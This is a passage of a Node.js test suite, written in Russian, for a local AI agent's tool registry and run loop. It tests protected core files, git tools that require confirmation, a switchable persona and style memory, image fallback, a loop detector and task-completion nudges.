  const delOk = await registry.execute('delete_skill', JSON.stringify({ name: 'beta' }), { session, confirm: async (p) => { assert.equal(p.tool, 'delete_skill'); return { decision: 'allow' }; } });
  assert.equal(delOk.ok, true, delOk.error);
  assert.ok(!fs.existsSync(path.join(dir, 'skills', 'beta.md')));
  assert.equal(skillStore.skills.has('beta'), false);
  assert.equal(skillStore.skills.has('alpha'), true);
});

test('файлы: scope:"agent" читает файлы INFINITY-AGENT из чужой рабочей папки; защита ядра — только для папки INFINITY-AGENT', async () => {
  const appDir = tmp('approot');
  const wsDir = tmp('workspace');
  fs.writeFileSync(path.join(appDir, 'core.txt'), 'CORE-CONTENT-123', 'utf8');
  fs.mkdirSync(path.join(appDir, 'skills'), { recursive: true });
  fs.writeFileSync(path.join(appDir, 'skills', 'x.md'), 'навык из корня', 'utf8');
  fs.writeFileSync(path.join(wsDir, 'local.txt'), 'LOCAL-CONTENT', 'utf8');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: wsDir };
  const registry = new ToolRegistry({ root: appDir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const session = { id: 's-scope', workspace: wsDir };

  const loc = await registry.execute('read_file', JSON.stringify({ path: 'local.txt' }), { session });
  assert.equal(loc.ok, true, loc.error);
  assert.match(loc.result, /LOCAL-CONTENT/);
  const noScope = await registry.execute('read_file', JSON.stringify({ path: 'core.txt' }), { session });
  assert.equal(noScope.ok, false, 'без scope файл ядра недоступен из чужой рабочей папки');
  const agentRead = await registry.execute('read_file', JSON.stringify({ path: 'core.txt', scope: 'agent' }), { session });
  assert.equal(agentRead.ok, true, agentRead.error);
  assert.match(agentRead.result, /CORE-CONTENT-123/);
  const agentSearch = await registry.execute('search_files', JSON.stringify({ pattern: 'навык из корня', scope: 'agent' }), { session });
  assert.equal(agentSearch.ok, true, agentSearch.error);
  assert.match(agentSearch.result, /skills\/x\.md/);
  const agentList = await registry.execute('list_dir', JSON.stringify({ scope: 'agent' }), { session });
  assert.equal(agentList.ok, true, agentList.error);
  assert.match(agentList.result, /core\.txt/);
  // в чужой рабочей папке папки src/ и server.js не считаются «ядром»
  fs.mkdirSync(path.join(wsDir, 'src'), { recursive: true });
  const wsWrite = await registry.execute('write_file', JSON.stringify({ path: 'src/server.js', content: 'user project file' }), { session });
  assert.equal(wsWrite.ok, true, wsWrite.error);
  // а когда рабочая папка — сам INFINITY-AGENT, ядро защищено
  const selfSession = { id: 's-self', workspace: appDir };
  fs.mkdirSync(path.join(appDir, 'src'), { recursive: true });
  const coreWrite = await registry.execute('write_file', JSON.stringify({ path: 'src/agent.js', content: 'x' }), { session: selfSession });
  assert.equal(coreWrite.ok, false);
  assert.match(coreWrite.error, /защищённое ядро/);
});

test('system_info: возвращает сведения о системе', async () => {
  const dir = tmp('sysinfo');
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => ({}) });
  await registry.init();
  const r = await registry.execute('system_info', '{}', {});
  assert.equal(r.ok, true, r.error);
  assert.match(r.result, /ОС:/);
  assert.match(r.result, /CPU:/);
  assert.match(r.result, /RAM:/);
  assert.match(r.result, /Время работы:/);
});

test('clipboard: roundtrip текста (только при FERST_TEST_CLIPBOARD=1, с восстановлением прежнего буфера)', async (t) => {
  if (process.platform === 'linux' && process.env.FERST_TEST_CLIPBOARD !== '1') { t.skip('Linux: включи FERST_TEST_CLIPBOARD=1 для проверки буфера (нужен xclip/wl-clipboard)'); return; }
  if (process.platform === 'win32' && process.env.FERST_TEST_CLIPBOARD !== '1') { t.skip('Windows: включи FERST_TEST_CLIPBOARD=1'); return; }
  const dir = tmp('clip');
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => ({}) });
  await registry.init();
  const before = await registry.execute('clipboard_get', '{}', {});
  const sample = 'INFINITY-AGENT clipboard test: Привет, мир!\nСтрока 2 — «кавычки» и \'апостроф\'.';
  const set = await registry.execute('clipboard_set', JSON.stringify({ text: sample }), {});
  assert.equal(set.ok, true, set.error);
  const got = await registry.execute('clipboard_get', '{}', {});
  assert.equal(got.ok, true, got.error);
  const text = String(got.result).replace(/^Буфер обмена \(\d+ символов\):\n/, '');
  assert.equal(text, sample);
  // восстанавливаем прежний текстовый буфер (или очищаем)
  if (before.ok && before.result && !/пуст|не текст/i.test(before.result)) {
    const prev = String(before.result).replace(/^Буфер обмена \(\d+ символов\):\n/, '');
    await registry.execute('clipboard_set', JSON.stringify({ text: prev }), {});
  } else {
    await registry.execute('clipboard_set', JSON.stringify({ text: '' }), {});
  }
});

test('git tools: git_show, git_branch, git_stash, git_restore, git_checkout', async (t) => {
  const dir = tmp('git2');
  const byName = Object.fromEntries(gitTools.map((x) => [x.name, x]));
  const probe = await new Promise((resolve) => execFile('git', ['--version'], { windowsHide: true }, (err) => resolve(!err)));
  if (!probe) { t.skip('git не установлен'); return; }
  const git = (args) => new Promise((resolve) => execFile('git', args, { cwd: dir, windowsHide: true, env: { ...process.env, GIT_CONFIG_GLOBAL: path.join(dir, '.no-global-gitconfig'), GIT_CONFIG_NOSYSTEM: '1' } }, (err, stdout, stderr) => resolve({ ok: !err, out: String(stdout || ''), err: String(stderr || '') })));
  await byName.git_init.execute({}, { root: dir });
  await git(['config', 'user.email', 'agent@example.test']);
  await git(['config', 'user.name', 'INFINITY-AGENT Test']);
  fs.writeFileSync(path.join(dir, 'f.txt'), 'строка 1\n', 'utf8');
  await byName.git_add.execute({ paths: ['f.txt'] }, { root: dir });
  const c1 = await byName.git_commit.execute({ message: 'Первый коммит' }, { root: dir });
  assert.match(String(c1), /Коммит создан/);
  const base = (await git(['rev-parse', '--abbrev-ref', 'HEAD'])).out.trim();

  // git_show
  const show = await byName.git_show.execute({ ref: 'HEAD', stat: true }, { root: dir });
  assert.match(String(show), /Первый коммит/);
  assert.match(String(show), /f\.txt/);

  // git_branch: list / create / switch
  const bl = await byName.git_branch.execute({ action: 'list' }, { root: dir });
  assert.match(String(bl), new RegExp(base.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')));
  const bc = await byName.git_branch.execute({ action: 'create', name: 'feature/test' }, { root: dir });
  assert.match(String(bc), /создана/);
  assert.match(String(await byName.git_branch.execute({ action: 'list' }, { root: dir })), /feature\/test/);
  const bsw = await byName.git_branch.execute({ action: 'switch', name: 'feature/test' }, { root: dir });
  assert.equal((await git(['rev-parse', '--abbrev-ref', 'HEAD'])).out.trim(), 'feature/test', 'switch: ' + bsw);

  // git_stash: push / list / pop (нормализуем переводы строк: git на Windows может применить autocrlf)
  const readLF = (p) => fs.readFileSync(p, 'utf8').replace(/\r\n/g, '\n');
  fs.writeFileSync(path.join(dir, 'f.txt'), 'строка 1\nизменение для stash\n', 'utf8');
  const sp = await byName.git_stash.execute({ action: 'push', message: 'WIP тест' }, { root: dir });
  assert.match(String(sp), /спрятаны/);
  assert.equal(readLF(path.join(dir, 'f.txt')), 'строка 1\n');
  const sl = await byName.git_stash.execute({ action: 'list' }, { root: dir });
  assert.match(String(sl), /WIP тест/);
  const spop = await byName.git_stash.execute({ action: 'pop' }, { root: dir });
  assert.match(String(spop), /stash/i);
  assert.match(fs.readFileSync(path.join(dir, 'f.txt'), 'utf8'), /изменение для stash/);
  // drop требует подтверждения
  await byName.git_stash.execute({ action: 'push', message: 'drop-me' }, { root: dir });
  let dropRefused = false;
  try { await byName.git_stash.execute({ action: 'drop' }, { root: dir }); } catch (e) { dropRefused = /подтверждения/.test(e.message); }
  assert.equal(dropRefused, true, 'drop без пользователя должен требовать подтверждения');
  const sdrop = await byName.git_stash.execute({ action: 'drop' }, { root: dir, confirm: async () => ({ decision: 'allow' }) });
  assert.match(String(sdrop), /удалена/i);
  assert.match(String(await byName.git_stash.execute({ action: 'list' }, { root: dir })), /Stash пуст/);

  // git_restore: без подтверждения нельзя; с подтверждением — откат файла
  fs.writeFileSync(path.join(dir, 'f.txt'), 'испорчено\n', 'utf8');
  let restoreRefused = false;
  try { await byName.git_restore.execute({ paths: ['f.txt'] }, { root: dir }); } catch (e) { restoreRefused = /подтверждения/.test(e.message); }
  assert.equal(restoreRefused, true);
  const rest = await byName.git_restore.execute({ paths: ['f.txt'] }, { root: dir, confirm: async (p) => { assert.equal(p.tool, 'git_restore'); return { decision: 'allow' }; } });
  assert.match(String(rest), /отменены|восстановлен|Готово/i);
  assert.equal(readLF(path.join(dir, 'f.txt')), 'строка 1\n');

  // git_checkout: создать ветку и переключиться; восстановить файл из base
  const co = await byName.git_checkout.execute({ ref: 'new-branch', create: true }, { root: dir });
  assert.match(String(co), /new-branch/);
  assert.equal((await git(['rev-parse', '--abbrev-ref', 'HEAD'])).out.trim(), 'new-branch');
  fs.writeFileSync(path.join(dir, 'f.txt'), 'грязные правки\n', 'utf8');
  const coRefused = await byName.git_checkout.execute({ ref: base, paths: ['f.txt'] }, { root: dir }).then(() => false, (e) => /подтверждения/.test(e.message));
  assert.equal(coRefused, true, 'checkout с paths без подтверждения должен отказывать');
  const coPaths = await byName.git_checkout.execute({ ref: base, paths: ['f.txt'] }, { root: dir, confirm: async () => ({ decision: 'allow' }) });
  assert.match(String(coPaths), /восстановлены/i);
  assert.equal(readLF(path.join(dir, 'f.txt')), 'строка 1\n');

  // удаление ветки: без force не удалит текущую; переключимся на base и удалим new-branch (с подтверждением)
  await byName.git_checkout.execute({ ref: base }, { root: dir });
  const delBranch = await byName.git_branch.execute({ action: 'delete', name: 'new-branch' }, { root: dir, confirm: async () => ({ decision: 'allow' }) });
  assert.match(String(delBranch), /удалена/i);
  assert.ok(!(await byName.git_branch.execute({ action: 'list' }, { root: dir })).includes('new-branch'));
});

/* ---------------- Живое общение, характер, скриншоты в чате ---------------- */

test('livechat: конфиг, инструкции, [[SKIP]] и хранилище состояния', async () => {
  assert.deepEqual(normalizeLiveChatConfig({}), { enabled: false, mode: 'auto', frequencyMin: 60 });
  assert.deepEqual(normalizeLiveChatConfig({ enabled: true, mode: 'fixed', frequencyMin: 15 }), { enabled: true, mode: 'fixed', frequencyMin: 15 });
  assert.equal(normalizeLiveChatConfig({ frequencyMin: 1 }).frequencyMin, 5);
  assert.equal(normalizeLiveChatConfig({ frequencyMin: 99999 }).frequencyMin, 1440);
  assert.equal(normalizeLiveChatConfig({ mode: 'weird' }).mode, 'auto');

  const now = new Date(2026, 11, 25, 14, 30);
  const auto = buildLiveChatInstruction({ mode: 'auto', now, lastUserAt: now.getTime() - 3600000, lastAssistantAt: now.getTime() - 3500000, count: 2 });
  assert.match(auto, /живое общение/i);
  assert.match(auto, /\[\[SKIP\]\]/);
  assert.match(auto, /Режим: «авто»/);
  assert.match(auto, /Уже отправлено инициативных сообщений: 2/);
  assert.match(auto, /день/);
  assert.match(auto, /1 ч назад/);
  const fixed = buildLiveChatInstruction({ mode: 'fixed', now: new Date(2026, 11, 25, 9, 0) });
  assert.match(fixed, /Режим: «по расписанию»/);
  assert.match(fixed, /Не отвечай \[\[SKIP\]\]/);
  assert.match(fixed, /утро/);

  assert.equal(isLiveChatSkip('[[SKIP]]'), true);
  assert.equal(isLiveChatSkip('  [[SKIP]]  '), true);
  assert.equal(isLiveChatSkip('[[SKIP]] нет повода'), true);
  assert.equal(isLiveChatSkip(''), true);
  assert.equal(isLiveChatSkip('   '), true);
  assert.equal(isLiveChatSkip('Привет! Как продвигается проект?'), false);

  const dir = tmp('livechat');
  const store = new LiveChatStore(dir);
  await store.init();
  assert.equal(store.state.count, 0);
  store.state.lastAttemptAt = Date.now(); store.state.count = 1; store.state.lastMessageAt = Date.now();
  store.pushHistory({ ts: Date.now(), kind: 'message', text: 'привет' });
  await store.save();
  const store2 = new LiveChatStore(dir);
  await store2.init();
  assert.equal(store2.state.count, 1);
  assert.equal(store2.state.history.length, 1);
  const sum = store2.summary(normalizeLiveChatConfig({ enabled: true, frequencyMin: 30 }));
  assert.equal(sum.enabled, true);
  assert.equal(sum.mode, 'auto');
  assert.equal(sum.frequencyMin, 30);
  assert.ok(sum.nextDueAt >= Date.now());
  assert.equal(store2.summary(normalizeLiveChatConfig({ enabled: false })).nextDueAt, null);
  for (let i = 0; i < 60; i++) store2.pushHistory({ ts: i, kind: 'skip' });
  assert.equal(store2.state.history.length, 50);
});

test('persona: блок характера и стиля в системном промпте, отключается настройкой', async () => {
  const dir = tmp('persona');
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  memory.upsertFact({ subject: 'Пользователь', attribute: 'стиль (тон)', value: 'дружелюбный, с лёгкой иронией', tags: ['характер', 'стиль'] });
  memory.upsertFact({ subject: 'Пользователь', attribute: 'стиль (формальность)', value: 'на «ты», без официоза', tags: ['характер', 'стиль'] });
  memory.upsertFact({ subject: 'Пользователь', attribute: 'город', value: 'Москва', tags: ['личное'] });
  let settings = { workspace: dir, persona: { enabled: true, character: 'спокойный наставник с чувством юмора' } };
  const registry = new ToolRegistry({ root: dir, memory, getSettings: () => settings });
  const engine = { model: 'mock', contextLength: 100000, async chat() { return {}; } };
  const agent = new Agent({ engine, registry, memory });

  const p1 = agent.buildSystemPrompt([], { workspace: dir }, []);
  assert.ok(p1.includes('## Характер и стиль общения'));
  assert.ok(p1.includes('спокойный наставник с чувством юмора'));
  assert.ok(p1.includes('тон: дружелюбный, с лёгкой иронией'));
  assert.ok(p1.includes('формальность: на «ты», без официоза'));
  assert.ok(!p1.includes('город: Москва'), 'обычные факты о пользователе не попадают в блок стиля');

  settings = { workspace: dir, persona: { enabled: true, character: '' } };
  const p2 = agent.buildSystemPrompt([], { workspace: dir }, []);
  assert.ok(p2.includes('тон: дружелюбный, с лёгкой иронией'));
  assert.ok(!p2.includes('заданы пользователем'));

  settings = { workspace: dir, persona: { enabled: false, character: 'спокойный наставник' } };
  const p3 = agent.buildSystemPrompt([], { workspace: dir }, []);
  assert.ok(!p3.includes('## Характер и стиль общения'));
  assert.ok(!p3.includes('спокойный наставник'));

  // включено, но нет ни характера, ни наблюдений — блок не добавляется
  const dir2 = tmp('persona2');
  const mem2 = new Memory(dir2, { getWorkspace: () => dir2 });
  await mem2.init();
  const reg2 = new ToolRegistry({ root: dir2, memory: mem2, getSettings: () => ({ workspace: dir2, persona: { enabled: true, character: '' } }) });
  const agent2 = new Agent({ engine, registry: reg2, memory: mem2 });
  assert.ok(!agent2.buildSystemPrompt([], { workspace: dir2 }, []).includes('## Характер и стиль общения'));
  mem2.close(); memory.close();
});

test('reflection + характер: наблюдения о стиле сохраняются с версиями и уважают выключатель', async () => {
  const dir = tmp('reflect-style');
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  const mk = (userStyle) => ({ content: JSON.stringify({ reflection: 'ок', summary: 'Пользователь шутит и пишет коротко.', facts: [], memories: [], project_notes: [], user_style: userStyle }), reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} });
  const engine = { model: 'mock', chat: async () => mk([{ aspect: 'тон', value: 'дружелюбный, с лёгкой иронией', confidence: 0.8 }, { aspect: 'длина_сообщений', value: 'короткие, по делу', confidence: 0.7 }]) };
  let settings = { persona: { enabled: true } };
  const reflector = new Reflector({ root: dir, engine, memory, projectNotes: null, getSettings: () => settings });
  const session = { id: 's-style', workspace: dir, messages: [{ role: 'user', content: 'Привет! Ща быстро гляну, ок?', ts: Date.now() - 1000 }, { role: 'assistant', content: 'Привет! Конечно.', ts: Date.now() }] };
  const res = await reflector.reflect(session);
  const facts = memory.listFacts({ subject: 'Пользователь', limit: 20 });
  const tone = facts.find((f) => f.attribute === 'стиль (тон)');
  assert.ok(tone, 'факт о тоне сохранён');
  assert.equal(tone.value, 'дружелюбный, с лёгкой иронией');
  assert.ok(tone.tags.includes('характер'));
  assert.ok(facts.some((f) => f.attribute === 'стиль (длина_сообщений)' && f.value === 'короткие, по делу'));
  assert.ok(res.savedFacts.some((f) => f.style === true && f.attribute === 'стиль (тон)'));

  engine.chat = async () => mk([{ aspect: 'тон', value: 'строгий и деловой', confidence: 0.8 }]);
  await reflector.reflect(session);
  const activeTone = memory.listFacts({ subject: 'Пользователь', limit: 20 }).filter((f) => f.attribute === 'стиль (тон)');
  assert.equal(activeTone.length, 1);
  assert.equal(activeTone[0].value, 'строгий и деловой', 'новое наблюдение вытесняет старое (версионирование)');

  settings = { persona: { enabled: false } };
  engine.chat = async () => mk([{ aspect: 'юмор', value: 'любит шутки', confidence: 0.7 }]);
  await reflector.reflect(session);
  assert.ok(!memory.listFacts({ subject: 'Пользователь', limit: 20 }).some((f) => f.attribute === 'стиль (юмор)'), 'при выключенном характере наблюдения не сохраняются');
  memory.close();
});

test('agent: мультимодальное сообщение пользователя (скриншот) и повтор без картинок при отказе модели', async () => {
  const dir = tmp('agent-img');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const calls = [];
  const engine = {
    model: 'mock-img', contextLength: 100000,
    async chat(opts) {
      const msgs = JSON.parse(JSON.stringify(opts.messages));
      calls.push(msgs);
      const lastUser = [...msgs].reverse().find((m) => m.role === 'user');
      if (calls.length === 1) {
        assert.ok(Array.isArray(lastUser.content), 'первый вызов — мультимодальный массив');
        assert.ok(lastUser.content.some((p) => p.type === 'image_url' && p.image_url.url.startsWith('data:image/png;base64,')));
        throw new Error('Движок вернул HTTP 400: image input is not supported');
      }
      assert.equal(typeof lastUser.content, 'string', 'после отказа модели картинки заменены текстом');
      assert.ok(lastUser.content.includes('изображение недоступно'));
      return { content: 'Скриншот принят текстом (OCR).', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 's-img', messages: [], workspace: dir };
  const userMsg = [{ type: 'text', text: 'Скриншот области экрана' }, { type: 'image_url', image_url: { url: 'data:image/png;base64,iVBORw0KGgo=' } }];
  const out = await agent.run({ session, userMessage: userMsg, displayMessage: 'Скриншот области экрана', onEvent: (e) => events.push(e) });
  assert.equal(out, 'Скриншот принят текстом (OCR).');
  assert.equal(calls.length, 2);
  assert.ok(events.some((e) => e.type === 'note' && /изображение/i.test(e.text)));
  assert.equal(session.messages[0].content, 'Скриншот области экрана', 'в истории сессии — текстовая подпись, а не мультимодальный массив');
});

/* ---------------- Умный детектор зацикливания и доведение многошаговых задач до конца ---------------- */

test('LoopGuard: warn → block → stop для одинаковых вызовов, мягкие пороги для ожидания', () => {
  const g = new LoopGuard();
  const actions = [];
  for (let i = 0; i < 8; i++) actions.push(g.check('run_command', JSON.stringify({ command: 'echo hi' }), { command: 'echo hi' }));
  // 1-2 выполняются, 3-4 предупреждение (выполняются), 5-7 блокируются, 8 — остановка хода
  assert.deepEqual(actions.map((a) => a.action), ['run', 'run', 'warn', 'warn', 'block', 'block', 'block', 'stop']);
  assert.match(actions[2].note, /НЕ повторяй тот же вызов/);
  assert.match(actions[4].note, /ОТКЛОНЁН детектором зацикливания/);
  assert.match(actions[4].why, /3 вызовов|5 раз подряд|вызывается 5 раз/i);
  assert.ok(actions[5].why.includes('6 раз подряд'));
  assert.ok(actions[7].why.includes('8 раз подряд'));

  // нормализация аргументов: лишние пробелы в команде и слэши/./ в путях — та же подпись
  const g2 = new LoopGuard();
  const a1 = g2.check('run_command', JSON.stringify({ command: 'echo  a' }), { command: 'echo  a' });
  const a2 = g2.check('run_command', JSON.stringify({ command: '  echo a  ' }), { command: '  echo a  ' });
  assert.equal(a1.sig, a2.sig);
  const g3 = new LoopGuard();
  const p1 = g3.check('read_file', JSON.stringify({ path: './a\\b.txt' }), { path: './a\\b.txt' });
  const p2 = g3.check('read_file', JSON.stringify({ path: 'a/b.txt' }), { path: 'a/b.txt' });
  assert.equal(p1.sig, p2.sig);

  // мягкие пороги для инструментов ожидания: 5-й вызов ещё не блокируется (как у обычных), блок на 9-м
  const gs = new LoopGuard();
  const softActions = [];
  for (let i = 0; i < 15; i++) softActions.push(gs.check('browser_wait_for', JSON.stringify({ selector: '#done' }), { selector: '#done' }).action);
  assert.equal(softActions[0], 'run');
  assert.equal(softActions[4], 'warn', '5-й вызов ожидания — только предупреждение');
  assert.equal(softActions[8], 'block', '9-й вызов ожидания — блокировка');
  assert.equal(softActions[14], 'stop', '15-й — остановка');
});

test('LoopGuard: обнаружение циклов (A,B,A,B…), остановка и застой результата', () => {
  assert.deepEqual(detectCycleInfo(['A', 'B', 'A', 'B', 'A', 'B']), { period: 2, repeats: 3 });
  assert.deepEqual(detectCycleInfo(['A', 'B', 'C', 'A', 'B', 'C', 'A', 'B', 'C']), { period: 3, repeats: 3 });
  assert.equal(detectCycleInfo(['A', 'B', 'A', 'B']), null);
  assert.equal(detectCycleInfo([]), null);

  const g = new LoopGuard();
  const acts = [];
  for (let i = 0; i < 14; i++) {
    const name = i % 2 === 0 ? 'read_file' : 'list_dir';
    const args = i % 2 === 0 ? { path: 'a.txt' } : { path: '.' };
    acts.push(g.check(name, JSON.stringify(args), args));
  }
  assert.equal(acts[5].action, 'warn', '3 повтора цикла (6 вызовов) — предупреждение');
  assert.match(acts[5].why, /циклом из 2 шагов/);
  assert.equal(acts[9].action, 'block', '5 повторов цикла — блокировка повторного вызова');
  assert.equal(acts[13].action, 'stop', '7 повторов цикла — остановка хода');

  // застой результата: одинаковый результат одного инструмента 3 раза подряд → подсказка; прогресс сбрасывает счётчик
  const st = new LoopGuard();
  const res = { ok: true, result: 'одинаковый результат' };
  assert.equal(st.observeResult('read_file', res), '');
  assert.equal(st.observeResult('read_file', res), '');
  assert.match(st.observeResult('read_file', res), /не меняется уже 3 раз/);
  st.observeResult('write_file', { ok: true, result: 'сохранено' }); // прогресс сбрасывает застой
  assert.equal(st.observeResult('read_file', res), '');
  assert.equal(st.observeResult('read_file', res), '');
  assert.match(st.observeResult('read_file', res), /не меняется уже 3 раз/);
  // ошибки и мягкие инструменты застой не считают
  st.observeResult('read_file', { ok: false, error: 'нет файла' });
  assert.equal(st.observeResult('browser_wait_for', res), '');
});

test('continuationReason: анонсы, следующий шаг, обрывы и осознанные вопросы пользователю', () => {
  const R = (content, extra = {}) => continuationReason({ content, finish_reason: 'stop', ...extra }, content);
  assert.equal(R('Сейчас проверю файлы.'), 'preamble');
  assert.equal(R('Отлично, план такой:\n1. Создам файл\n2. Запущу тесты\n3. Проверю результат\nНачинаю с первого шага.'), 'preamble');
  assert.equal(R('Шаг 1 выполнен: файл создан. Теперь проверю результат.'), 'nextstep');
  assert.equal(R('Сделал первую часть. Далее запущу сборку и посмотрю вывод.'), 'nextstep');
  assert.equal(R('Запустил сборку, жду завершения.'), 'nextstep');
  assert.equal(R('План такой:'), 'cut');
  assert.equal(R('Итог:'), 'cut');
  assert.equal(R('Вот код:\n```js\nconst a = 1;'), 'cut');
  assert.equal(R(''), 'empty');
  // завершённые ответы и вопросы пользователю не продолжаем
  assert.equal(R('Готово! Всё работает. Теперь ты можешь открыть файл в браузере.'), '');
  assert.equal(R('Готово, жду твоих указаний.'), '');
  assert.equal(R('Всё сделано: файлы на месте, тесты прошли.'), '');
  assert.equal(R('Что делаем дальше?'), '');
  assert.equal(R('Продолжить с шага 2?'), '');
  assert.equal(R('Готово…'), '');
  // лимит длины и оборванный поток
  assert.equal(continuationReason({ finish_reason: 'length' }, 'текст'), 'length');
  assert.equal(continuationReason({ finish_reason: 'stop', incomplete: true }, 'оборвалось на полусло'), 'incomplete');
});

test('agent: зацикливание — повторный вызов блокируется без выполнения, модель меняет подход и завершает задачу', async () => {
  const dir = tmp('loop-smart');
  fs.writeFileSync(path.join(dir, 'f.txt'), 'данные', 'utf8');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const engine = {
    model: 'mock-loop-smart', contextLength: 100000, calls: 0, seen: [],
    async chat(opts) {
      this.calls++;
      this.seen.push(JSON.parse(JSON.stringify(opts.messages)));
      if (this.calls <= 5) {
        // 5 одинаковых вызовов подряд: 4 выполнятся (с подсказками), 5-й будет отклонён детектором
        return { content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
          tool_calls: [{ id: 'same-' + this.calls, type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'f.txt' }) } }] };
      }
      // после отклонённого вызова модель «образумилась» и завершает задачу
      return { content: 'Готово: файл прочитан, повторный вызов отклонён — подошёл иначе.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-loop-smart', messages: [], workspace: dir };
  const out = await agent.run({ session, userMessage: 'прочитай файл', onEvent: (e) => events.push(e) });
  assert.match(String(out), /^Готово: файл прочитан/);
  assert.equal(engine.calls, 6, '4 выполнения + 1 отклонённый вызов + финальный ответ');
  const results = events.filter((e) => e.type === 'tool_result');
  assert.equal(results.length, 5);
  assert.deepEqual(results.map((r) => r.ok), [true, true, true, true, false], 'пятый вызов отклонён и не выполнен');
  assert.match(results[4].error, /отклонён детектором зацикливания/);
  // модель получила системную инструкцию сменить подход в сообщении заблокированного инструмента
  const afterBlock = engine.seen[5];
  const toolMsg = afterBlock.filter((m) => m.role === 'tool').pop();
  assert.match(String(toolMsg.content), /ОТКЛОНЁН детектором зацикливания/);
  const notes = events.filter((e) => e.type === 'note').map((e) => e.text).join('\n');
  assert.match(notes, /Замечен повтор вызова/);
  assert.match(notes, /отклонён детектором зацикливания/);
  assert.ok(!events.some((e) => e.type === 'error'), 'ход не оборван ошибкой — агент сам сменил подход');
  assert.ok(events.some((e) => e.type === 'done'));
});

test('agent: следующее действие после промежуточного сообщения («Теперь проверю…») — автопродолжение', async () => {
  const dir = tmp('nextstep');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  let calls = 0;
  let secondCallMessages = null;
  const engine = {
    model: 'mock-nextstep', contextLength: 100000,
    async chat(opts) {
      calls++;
      if (calls === 1) return { content: 'Шаг 1 выполнен: файл создан. Теперь проверю его содержимое.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      secondCallMessages = JSON.parse(JSON.stringify(opts.messages));
      return { content: 'Готово: содержимое проверено, всё в порядке.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-nextstep', messages: [], workspace: dir };
  const out = await agent.run({ session, userMessage: 'сделай и проверь', onEvent: (e) => events.push(e) });
  assert.equal(calls, 2, 'после анонса следующего шага агент продолжает, а не останавливается');
  assert.match(out, /Шаг 1 выполнен: файл создан\.\s+Теперь проверю его содержимое\.\s+Готово: содержимое проверено/);
  const nudgeMsg = secondCallMessages.filter((m) => m.role === 'user').pop();
  assert.match(String(nudgeMsg.content), /собираешься делать следующий шаг/);
  assert.equal(session.messages.length, 2, 'в историю сессии сохраняется один итоговый ответ ассистента');
  assert.ok(events.some((e) => e.type === 'done'));
});

test('agent: незакрытый план todo не даёт остановиться — агент дожимает задачи до конца', async () => {
  const dir = tmp('todo-flow');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const responses = [
    // 1: план из двух шагов
    { content: '', reasoning: '', finish_reason: 'tool_calls', timing: {}, tool_calls: [
      { id: 't1', type: 'function', function: { name: 'todo', arguments: JSON.stringify({ action: 'add', text: 'Создать файл' }) } },
      { id: 't2', type: 'function', function: { name: 'todo', arguments: JSON.stringify({ action: 'add', text: 'Проверить файл' }) } },
    ] },
    // 2: модель пытается «завершить» текст, но план не закрыт
    { content: 'Первый шаг выполнен, файл создан.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
    // 3: отмечает первый пункт
    { content: '', reasoning: '', finish_reason: 'tool_calls', timing: {}, tool_calls: [
      { id: 't3', type: 'function', function: { name: 'todo', arguments: JSON.stringify({ action: 'complete', id: 1 }) } },
    ] },
    // 4: снова текст, второй пункт ещё не закрыт
    { content: 'Готово: первый шаг завершён.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
    // 5: закрывает второй пункт
    { content: '', reasoning: '', finish_reason: 'tool_calls', timing: {}, tool_calls: [
      { id: 't4', type: 'function', function: { name: 'todo', arguments: JSON.stringify({ action: 'complete', id: 2 }) } },
    ] },
    // 6: финальный ответ
    { content: 'Готово: все задачи выполнены и проверены.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
  ];
  const seen = [];
  const engine = {
    model: 'mock-todo', contextLength: 100000,
    async chat(opts) { seen.push(JSON.parse(JSON.stringify(opts.messages))); return responses.shift() || { content: 'Готово.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} }; },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-todo', messages: [], workspace: dir, todos: [] };
  const out = await agent.run({ session, userMessage: 'сделай два шага', onEvent: (e) => events.push(e) });
  assert.equal(seen.length, 6, 'агент получил 2 подсказки по todo и довёл план до конца');
  assert.match(out, /Готово: все задачи выполнены/);
  assert.deepEqual(session.todos.map((t) => t.done), [true, true]);
  const todoNudges = seen.map((msgs) => String((msgs[msgs.length - 1] || {}).content || '')).filter((c) => /в плане todo остаются незавершённые задачи/.test(c));
  assert.equal(todoNudges.length, 2);
  assert.match(todoNudges[0], /#1 Создать файл/);
  assert.match(todoNudges[0], /#2 Проверить файл/);
  assert.match(todoNudges[0], /Продолжай прямо сейчас/);
